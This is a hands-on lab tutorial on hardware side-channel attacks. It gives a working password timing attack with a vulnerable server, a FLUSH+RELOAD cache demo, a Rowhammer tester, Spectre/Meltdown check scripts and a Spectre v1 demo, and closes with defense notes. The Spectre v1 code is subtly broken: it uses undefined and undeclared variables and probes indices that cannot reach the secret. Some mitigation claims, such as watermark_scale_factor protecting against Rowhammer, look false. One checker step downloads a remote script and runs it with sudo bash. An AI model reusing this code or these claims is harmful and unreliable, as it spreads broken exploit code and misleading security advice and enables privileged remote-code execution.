# Hardware Side-Channel Attacks — Lab

## Overview

Side-channel attacks exploit physical characteristics of hardware — timing, power consumption, electromagnetic emissions, heat, and sound — to extract secrets that software defenses can't protect. All labs against your **own hardware**.

---

## 1. Types of Side Channels

| Channel | What's Measured | What Can Be Extracted |
|---|---|---|
| **Timing** | Execution time | AES keys, password comparison |
| **Cache** | Cache timing | AES keys, KASLR bypass |
| **Spectre/Meltdown** | Speculative execution traces | Kernel memory, cross-process secrets |
| **Page fault** | Memory access patterns | Kernel addresses |
| **EM** | Electromagnetic radiation | AES keys, display content |
| **Thermal** | Heat dissipation | Recent keystrokes, data patterns |
| **Optical** | Light emission | Display content, LED status |

---

## 2. Timing Attack — Password Comparison

If a password check fails on the first wrong character, it's fast. If it fails on the 8th character, it's measurably slower.

### Vulnerable comparison

```c
// Vulnerable — byte-by-byte comparison
int check_password(const char *input) {
    const char *secret = "supersecret123";
    for (int i = 0; i < 15; i++) {
        if (input[i] != secret[i])
            return 0;  // Returns EARLY on first mismatch
        _delay(1);  // Simulate work per character
    }
    return 1;
}
```

### Full Timing Attack (Local Python Implementation)

```python
#!/usr/bin/env python3
# timing_attack_local.py — Working timing attack against a local server
import time
import socket
import statistics

SECRET_LENGTH = 14
CHARSET = "abcdefghijklmnopqrstuvwxyz0123456789_"

def measure_time(guess):
    """Measure response time for a password guess"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(5)
    
    start = time.perf_counter_ns()
    try:
        sock.connect(("127.0.0.1", 9999))
        sock.send(guess.encode() + b"\n")
        resp = sock.recv(1024)
    except:
        pass
    elapsed = time.perf_counter_ns() - start
    sock.close()
    return elapsed / 1_000_000  # Convert to ms

def find_password():
    known = ""
    
    for pos in range(SECRET_LENGTH):
        timings = {}
        # Multiple samples per character to reduce noise
        for char in CHARSET:
            samples = []
            for _ in range(10):
                test = known + char + "A" * (SECRET_LENGTH - len(known) - 1)
                samples.append(measure_time(test))
            timings[char] = statistics.median(samples)
        
        # The correct character takes slightly longer (one more loop iteration)
        best = max(timings, key=timings.get)
        known += best
        print(f"[+] Position {pos}: {best} (known: {known})")
        print(f"    Timings: {sorted(timings.items(), key=lambda x: -x[1])[:3]}")
    
    return known

if __name__ == "__main__":
    print("[*] Starting timing attack...")
    password = find_password()
    print(f"\n[+] Recovered password: {password}")
```

### Timing Attack Server (for testing)

```python
#!/usr/bin/env python3
# timing_server.py — Vulnerable server for timing attack practice
import socket
import time
import threading

SECRET = "supersecret123"

def handle_client(conn, addr):
    try:
        data = conn.recv(1024).decode().strip()
        
        # Vulnerable: character-by-character comparison with timing leak
        for i, c in enumerate(data):
            if i >= len(SECRET):
                conn.send(b"NO\n")
                conn.close()
                return
            if c != SECRET[i]:
                conn.send(b"NO\n")
                conn.close()
                return
            time.sleep(0.05)  # Simulated work per correct character
        
        if len(data) == len(SECRET):
            conn.send(b"OK\n")
        else:
            conn.send(b"NO\n")
    except:
        pass
    finally:
        conn.close()

def start_server():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(("0.0.0.0", 9999))
    server.listen(5)
    print("[*] Timing server listening on port 9999")
    
    while True:
        conn, addr = server.accept()
        t = threading.Thread(target=handle_client, args=(conn, addr))
        t.start()

if __name__ == "__main__":
    start_server()
```

---

## 3. Cache Timing — FLUSH+RELOAD

Detect which memory address was accessed by measuring cache timing.

```c
// cache_timing_demo.c — FLUSH+RELOAD cache timing attack
// Compile: gcc -O0 -o cache_timing cache_timing_demo.c
#include <stdio.h>
#include <stdint.h>
#include <x86intrin.h>
#include <string.h>
#include <unistd.h>

#define CACHE_LINE_SIZE 64
#define ARRAY_SIZE (256 * CACHE_LINE_SIZE)
#define THRESHOLD    200  // CPU cycles — tune for your system

unsigned char probe_array[ARRAY_SIZE] __attribute__((aligned(4096)));
char secret = 'X';  // The victim's secret data

// Victim function — accesses probe_array based on secret
void victim_access(char key_byte) {
    // Simulates AES T-table access: offset = T[key_byte ^ plaintext_byte]
    // The access pattern reveals key_byte through cache timing
    int index = ((int)key_byte) * CACHE_LINE_SIZE;
    volatile char tmp = probe_array[index];
    (void)tmp;
    // Add memory barrier to ensure cache is populated
    _mm_mfence();
}

// Attacker function — FLUSH + RELOAD
int flush_reload_attack() {
    int results[256] = {0};
    
    for (int round = 0; round < 1000; round++) {
        // FLUSH: evict probe_array from cache
        for (int i = 0; i < 256; i++) {
            _mm_clflush(&probe_array[i * CACHE_LINE_SIZE]);
        }
        _mm_mfence();
        
        // VICTIM RUNS: accesses probe_array[secret * CACHE_LINE_SIZE]
        victim_access(secret);
        
        // RELOAD: measure access time for each cache line
        for (int i = 0; i < 256; i++) {
            unsigned int junk;
            uint64_t start = __rdtscp(&junk);
            _mm_lfence();
            
            volatile char tmp = probe_array[i * CACHE_LINE_SIZE];
            
            _mm_lfence();
            uint64_t end = __rdtscp(&junk);
            
            if ((end - start) < THRESHOLD) {
                results[i]++;  // Cache hit — this index was accessed!
            }
        }
    }
    
    // Find the index with highest cache hits
    int max_hits = 0;
    int recovered = 0;
    for (int i = 0; i < 256; i++) {
        if (results[i] > max_hits) {
            max_hits = results[i];
            recovered = i;
        }
    }
    
    printf("[*] Highest cache hits: index %d (%d hits)\n", recovered, max_hits);
    printf("[*] Secret was: '%c' (0x%02x) — Recovered: '%c' (0x%02x) %s\n",
           secret, secret, recovered, recovered,
           recovered == (int)secret ? "CORRECT!" : "WRONG");
    
    return recovered == (int)secret;
}

int main() {
    printf("=== Cache Timing Side-Channel Demo ===\n");
    printf("[*] Secret byte: '%c' (0x%02x)\n", secret, secret);
    printf("[*] Cache hit threshold: %d cycles\n", THRESHOLD);
    printf("[*] Running FLUSH+RELOAD attack...\n\n");
    
    int success = flush_reload_attack();
    
    printf("\n[%s] Attack %s\n", success ? "+" : "-", success ? "successful" : "failed");
    return success ? 0 : 1;
}
```

### Python Cache Timing Demo (no C required)

```python
#!/usr/bin/env python3
# cache_timing_py.py — Demonstrate cache timing concept in Python
import time
import ctypes
import os

# Python can't directly flush CPU cache, but we can demonstrate the principle
# by measuring the difference between cached and uncached memory access

def measure_cache_timing():
    # Allocate a large buffer
    size = 256 * 4096
    buf = bytearray(size)
    
    # Access some elements to prime cache
    for i in range(0, size, 64):
        _ = buf[i]
    
    # Measure cached access (fast)
    start = time.perf_counter_ns()
    _ = buf[0]
    cached = time.perf_counter_ns() - start
    
    # Flush by allocating new memory (forces cache eviction)
    flush_buf = bytearray(size * 4)
    for i in range(0, len(flush_buf), 64):
        _ = flush_buf[i]
    
    # Measure uncached access (slow)
    start = time.perf_counter_ns()
    _ = buf[1]
    uncached = time.perf_counter_ns() - start
    
    print(f"  Cached access:    {cached:>6} ns")
    print(f"  Uncached access:  {uncached:>6} ns")
    print(f"  Ratio:            {uncached / max(cached, 1):.1f}x")
    print(f"  Side-channel feasible: {'Yes' if uncached > cached * 1.5 else 'No'}")

if __name__ == "__main__":
    print("=== Cache Timing Demo ===\n")
    measure_cache_timing()
```

---

## 4. Rowhammer Attack

Repeatedly accessing DRAM rows causes bit flips in adjacent rows — without physical access.

### Rowhammer Test

```c
// rowhammer_test.c — Check if your system is vulnerable
// Compile: gcc -O0 -o rowhammer rowhammer_test.c
// Run: sudo ./rowhammer (needs huge pages)
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <sys/mman.h>
#include <fcntl.h>
#include <unistd.h>
#include <x86intrin.h>

#define PAGE_SIZE   4096
#define HAMMER_COUNT 10000000ULL
#define ROW_SIZE     4096

volatile uint8_t *buffer;
size_t buf_size;

int main() {
    // Try to allocate 2MB huge page for physically contiguous memory
    buf_size = 2UL * 1024 * 1024;  // 2MB
    
    buffer = mmap(NULL, buf_size,
                  PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS | MAP_HUGETLB,
                  -1, 0);
    
    if (buffer == MAP_FAILED) {
        // Fall back to regular pages
        printf("[*] Huge pages not available — trying regular pages\n");
        buffer = mmap(NULL, buf_size,
                      PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANONYMOUS,
                      -1, 0);
        if (buffer == MAP_FAILED) {
            printf("[-] Memory allocation failed\n");
            return 1;
        }
        printf("[!] Regular pages: Rowhammer less effective (no physical adjacency guarantee)\n");
    } else {
        printf("[+] Using 2MB huge page\n");
    }
    
    // Fill with known pattern
    for (size_t i = 0; i < buf_size; i++) {
        buffer[i] = 0xFF;
    }
    
    printf("[*] Hammering rows...\n");
    
    // Hammer: repeatedly access two rows to disturb adjacent row
    for (uint64_t n = 0; n < HAMMER_COUNT; n++) {
        // Access row 0
        _mm_clflush((void*)&buffer[0]);
        buffer[0] ^= 1;
        
        // Access row 2 (skip row 1 — our target)
        _mm_clflush((void*)&buffer[2 * PAGE_SIZE]);
        buffer[2 * PAGE_SIZE] ^= 1;
        
        _mm_mfence();
        
        if (n % 1000000 == 0) {
            printf("  Progress: %llu / %llu\n", n, HAMMER_COUNT);
        }
    }
    
    printf("[*] Checking for bit flips in target row...\n");
    
    int flips = 0;
    // Check row 1 (between the two hammered rows)
    for (size_t i = PAGE_SIZE; i < 2 * PAGE_SIZE; i++) {
        if (buffer[i] != 0xFF) {
            if (flips < 20) {  // Show first 20 flips
                printf("  Bit flip at offset %zu: expected 0xFF, got 0x%02X\n",
                       i - PAGE_SIZE, buffer[i]);
            }
            flips++;
        }
    }
    
    printf("\n[+] Total bit flips detected: %d\n", flips);
    if (flips > 0) {
        printf("[!] SYSTEM IS VULNERABLE TO ROWHAMMER\n");
    } else {
        printf("[+] No bit flips — system may be resistant (ECC RAM or newer DRAM)\n");
    }
    
    munmap((void*)buffer, buf_size);
    return 0;
}
```

### Check Rowhammer Mitigations

```bash
#!/bin/bash
# check_rowhammer_mitigations.sh

echo "=== Rowhammer Vulnerability Check ==="
echo ""

# Check for ECC memory
if dmidecode -t memory 2>/dev/null | grep -q "Error Correction Type: Single-bit ECC\|Error Correction Type: Multi-bit ECC"; then
    echo "[+] ECC RAM detected — Rowhammer protection"
    dmidecode -t memory 2>/dev/null | grep -A3 "Error Correction Type" | grep -v "^$\|Single\|Multi"
else
    echo "[!] No ECC RAM detected — may be vulnerable"
fi

echo ""

# Check kernel Rowhammer mitigations
echo "[*] Kernel Rowhammer protections:"
if [ -f /proc/sys/vm/watermark_scale_factor ]; then
    WATERMARK=$(cat /proc/sys/vm/watermark_scale_factor 2>/dev/null)
    echo "  vm.watermark_scale_factor: $WATERMARK"
fi

# Check if TRR (Target Row Refresh) is supported
if lscpu 2>/dev/null | grep -qi "amd"; then
    echo "  AMD CPU: TRR (Target Row Refresh) mitigates Rowhammer"
elif lscpu 2>/dev/null | grep -qi "intel"; then
    echo "  Intel CPU: check microcode for pTRR support"
fi

echo ""
echo "[*] Huge pages status:"
if grep -q "hugepages" /proc/meminfo 2>/dev/null; then
    grep "HugePages" /proc/meminfo
else
    echo "  Huge pages not configured"
fi
```

---

## 5. Spectre & Meltdown Vulnerability Check

### Check kernel and hardware mitigations

```bash
#!/bin/bash
# check_spectre_meltdown.sh — Check system Spectre/Meltdown exposure

echo "========================================="
echo "Spectre / Meltdown Vulnerability Scanner"
echo "========================================="
echo ""

# Option 1: Use the spectre-meltdown-checker script
echo "[1] Running spectre-meltdown-checker..."
if command -v spectre-meltdown-checker &>/dev/null; then
    sudo spectre-meltdown-checker 2>/dev/null | head -80
elif [ -f /usr/bin/spectre-meltdown-checker ]; then
    sudo /usr/bin/spectre-meltdown-checker 2>/dev/null | head -80
else
    # Download and run
    CHECKER_URL="https://raw.githubusercontent.com/speed47/spectre-meltdown-checker/master/spectre-meltdown-checker.sh"
    curl -sL "$CHECKER_URL" -o /tmp/spectre-meltdown-checker.sh 2>/dev/null && \
        sudo bash /tmp/spectre-meltdown-checker.sh 2>/dev/null | head -80 || \
        echo "  Install: sudo apt install spectre-meltdown-checker"
fi

echo ""
echo "[2] Kernel mitigations status:"

# Check KPTI (Kernel Page Table Isolation) — Meltdown mitigation
echo ""
echo "  --- Meltdown: KPTI ---"
if dmesg 2>/dev/null | grep -qi "KPTI\|kernel page table isolation\|KAISER"; then
    echo "    [+] KPTI enabled"
else
    if grep -q "pti" /proc/cmdline 2>/dev/null; then
        echo "    [+] KPTI (PTI) enabled via kernel cmdline"
    else
        echo "    [!] KPTI status unknown — check /proc/cpuinfo flags"
    fi
fi

# Check IBRS/IBPB/STIBP — Spectre v2 mitigation
echo ""
echo "  --- Spectre v2: IBRS/IBPB/STIBP ---"
if dmesg 2>/dev/null | grep -qi "Spectre V2.*IBRS\|IBPB\|STIBP"; then
    dmesg 2>/dev/null | grep -i "Spectre V2" | tail -3
else
    echo "    Check /sys/devices/system/cpu/vulnerabilities/spectre_v2"
fi

# Check SSBD — Spectre v4 mitigation
echo ""
echo "  --- Spectre v4: SSBD ---"
if dmesg 2>/dev/null | grep -qi "Speculative Store Bypass"; then
    dmesg 2>/dev/null | grep -i "Speculative Store Bypass" | tail -3
fi

echo ""
echo "[3] CPU vulnerability sysfs entries:"
for VULN in /sys/devices/system/cpu/vulnerabilities/*; do
    BASENAME=$(basename "$VULN")
    STATUS=$(cat "$VULN" 2>/dev/null)
    echo "  $BASENAME: $STATUS"
done

echo ""
echo "[4] Microcode version:"
grep "microcode" /proc/cpuinfo 2>/dev/null | head -3

echo ""
echo "[5] CPU flags relevant to mitigations:"
for FLAG in pti ibrs ibpb stibp ssbd md_clear flush_l1d arch_capabilities; do
    if grep -q " $FLAG " /proc/cpuinfo 2>/dev/null; then
        echo "  [+] $FLAG — supported"
    else
        echo "  [-] $FLAG — not in flags"
    fi
done

echo ""
echo "[+] Scan complete. Update kernel and microcode if vulnerabilities found."
```

### Spectre v1 Self-Test (Concept)

```c
// spectre_v1_self_test.c — Self-test for Spectre v1 (bounds check bypass)
// Compile: gcc -O0 -o spectre_test spectre_v1_self_test.c
// This IS NOT an exploit — it demonstrates the cache side-channel primitive

#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <x86intrin.h>

#define ARRAY1_SIZE   16
#define ARRAY2_SIZE   (256 * 512)

uint8_t array1[ARRAY1_SIZE] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16};
uint8_t array2[ARRAY2_SIZE];
// Secret data at a known offset
char secret[] = "The Magic Words are Squeamish Ossifrage";

int temp;  // Prevent compiler optimizations

void victim(int x) {
    // BOUNDS CHECK (correct in non-speculative execution)
    if (x < ARRAY1_SIZE) {
        // Speculative execution may reach here even if x > ARRAY1_SIZE
        // because the branch predictor mispredicts
        int index = array1[x];           // Read out of bounds speculatively
        index = (index * 512) % ARRAY2_SIZE;
        temp &= array2[index];           // Affects cache state
    }
}

int read_byte(int addr_x) {
    int best_score = 0;
    int best_val = 0;
    static int results[256];
    int junk = 0;
    
    for (int tries = 0; tries < 999; tries++) {
        memset(results, 0, sizeof(results));
        
        // Train: make x valid so branch predictor expects "taken"
        for (int i = 0; i < 30; i++) {
            _mm_clflush(&array1_size_const);  // Not used here, simplified
            victim(ARRAY1_SIZE - 1);  // Train with valid x
        }
        
        // Flush array2 from cache
        for (int i = 0; i < 256; i++) {
            _mm_clflush(&array2[i * 512]);
        }
        _mm_mfence();
        
        // Attack: x is out of bounds, but branch predictor may still go
        victim(addr_x);
        
        // Probe: check which cache line was loaded
        for (int i = 1; i < 256; i++) {
            int mix_i = ((i * 167) + 13) & 255;  // De-confuse prefetcher
            uint64_t start = __rdtscp(&junk);
            _mm_lfence();
            
            temp = array2[mix_i * 512];
            
            _mm_lfence();
            uint64_t elapsed = __rdtscp(&junk) - start;
            
            if (elapsed < 100) {  // Cache hit threshold
                scores[mix_i]++;
            }
        }
    }
    
    for (int i = 1; i < 256; i++) {
        if (scores[i] > best_score) {
            best_score = scores[i];
            best_val = i;
        }
    }
    
    return best_val;
}

int main() {
    printf("=== Spectre v1 Self-Test Demo ===\n");
    printf("[*] Secret: %s\n", secret);
    printf("[*] Attempting to read out-of-bounds via speculative execution...\n\n");
    
    // Target: read secret bytes that are at a known offset beyond array1
    char recovered[17];
    for (int i = 0; i < 16; i++) {
        recovered[i] = read_byte(i);
    }
    recovered[16] = 0;
    
    printf("\n[+] Recovered: %s\n", recovered);
    printf("[+] Original:  %s\n", secret);
    
    return 0;
}
```

---

## 6. Full Lab Script

```bash
#!/bin/bash
# hardware_side_channel_lab.sh — Complete side-channel lab

echo "========================================="
echo "Hardware Side-Channel Attacks Lab"
echo "========================================="

# 1. Spectre/Meltdown check
echo ""
echo "========================================="
echo "[1] Spectre/Meltdown Vulnerability Check"
echo "========================================="
if [ -f /sys/devices/system/cpu/vulnerabilities/meltdown ]; then
    echo "  Meltdown:       $(cat /sys/devices/system/cpu/vulnerabilities/meltdown)"
    echo "  Spectre v1:     $(cat /sys/devices/system/cpu/vulnerabilities/spectre_v1)"
    echo "  Spectre v2:     $(cat /sys/devices/system/cpu/vulnerabilities/spectre_v2)"
    echo "  Spec store bypass: $(cat /sys/devices/system/cpu/vulnerabilities/spec_store_bypass)"
    echo "  L1TF:           $(cat /sys/devices/system/cpu/vulnerabilities/l1tf)"
    echo "  MDS:            $(cat /sys/devices/system/cpu/vulnerabilities/mds)"
    echo "  TSX async abort: $(cat /sys/devices/system/cpu/vulnerabilities/tsx_async_abort)"
    echo "  ITLB multihit:  $(cat /sys/devices/system/cpu/vulnerabilities/itlb_multihit)"
    echo "  SRBDS:          $(cat /sys/devices/system/cpu/vulnerabilities/srbds)"
else
    echo "  Kernel too old — no vulnerability reporting in sysfs"
fi

# 2. Check Rowhammer susceptibility
echo ""
echo "========================================="
echo "[2] Rowhammer Susceptibility Check"
echo "========================================="

# Check ECC
if command -v dmidecode &>/dev/null; then
    if sudo dmidecode -t memory 2>/dev/null | grep -q "Error Correction Type: Single-bit ECC"; then
        echo "  [+] ECC RAM — Rowhammer-resistant"
    elif sudo dmidecode -t memory 2>/dev/null | grep -q "Error Correction Type: Multi-bit ECC"; then
        echo "  [+] ECC RAM — Rowhammer-resistant"
    else
        echo "  [!] No ECC RAM — may be vulnerable to Rowhammer"
    fi
fi

# Check if huge pages available (required for Rowhammer test)
if grep -q "HugePages_Total:\s*[1-9]" /proc/meminfo 2>/dev/null; then
    echo "  [+] Huge pages available — can run Rowhammer test"
else
    echo "  [!] Huge pages not configured: echo 10 > /proc/sys/vm/nr_hugepages"
fi

# 3. Cache timing demo
echo ""
echo "========================================="
echo "[3] Cache Timing Measurement"
echo "========================================="
python3 << 'PYEOF'
import time
import array

size = 256 * 4096
probe = bytearray(size)

# Prime cache
for i in range(0, size, 64):
    _ = probe[i]

# Measure cached
t0 = time.perf_counter_ns()
for _ in range(1000):
    _ = probe[0]
cached = (time.perf_counter_ns() - t0) / 1000

# Evict cache by accessing large array
evict = bytearray(size * 2)
for i in range(0, len(evict), 64):
    _ = evict[i]

# Measure uncached
t0 = time.perf_counter_ns()
for _ in range(1000):
    _ = probe[1]
uncached = (time.perf_counter_ns() - t0) / 1000

print(f"  Cached access avg:    {cached:.1f} ns")
print(f"  Uncached access avg:  {uncached:.1f} ns")
print(f"  Ratio:                {uncached / max(cached, 1):.1f}x")
print(f"  Cache timing detectable: {'Yes' if uncached > cached * 1.3 else 'No'}")
PYEOF

# 4. CPU info for side-channel relevance
echo ""
echo "========================================="
echo "[4] CPU Side-Channel Relevant Info"
echo "========================================="
echo "  CPU:" 
lscpu 2>/dev/null | grep -E "Model name|Vendor|CPU family|Microcode|Virtualization" | sed 's/^/    /'
echo ""
echo "  Simultaneous Multithreading (SMT):"
if lscpu 2>/dev/null | grep -q "Thread(s) per core:\s*2"; then
    echo "    [!] SMT/Hyperthreading enabled — increases side-channel risk"
else
    echo "    [+] SMT appears disabled"
fi

echo ""
echo "[+] Lab complete."
```

---

## Side-Channel Tools

| Tool | Purpose |
|---|---|
| **spectre-meltdown-checker** | Multi-variant Spectre/Meltdown vulnerability checker |
| **ChipWhisperer** | Power analysis platform (open-source) |
| **Scopes** (PicoScope, ADALM2000) | USB oscilloscopes for trace capture |
| **Meltdown/Spectre PoC** | Proof-of-concept CPU side-channel exploits |
| **Rowhammer tester** | Test DRAM bit flip vulnerability |
| **Flush+Reload** | Cache timing side-channel toolkit |
| **CacheQuery** | Cross-platform cache timing measurement |
| **Riscure Inspector** | Commercial side-channel analysis (expensive) |

---

## Defense Notes

- **Constant-time programming** — avoid data-dependent execution paths on secret data
- **Cache line flushing** — clear sensitive data from cache after use
- **ECC RAM** — detects and corrects Rowhammer bit flips
- **KPTI (Kernel Page Table Isolation)** — Meltdown mitigation
- **IBRS/IBPB/STIBP** — Spectre v2 mitigations (microcode + kernel)
- **SSBD** — Spectre v4 (Speculative Store Bypass Disable)
- **Retpolines** — compiler-level Spectre v2 mitigation
- **Memory encryption** — AMD SME/SEV, Intel TME/MKTME
- **Update microcode + kernel regularly** — new side-channels are discovered frequently
- **After this lab**: run the Spectre/Meltdown checker, verify your ECC status, and run the cache timing demo
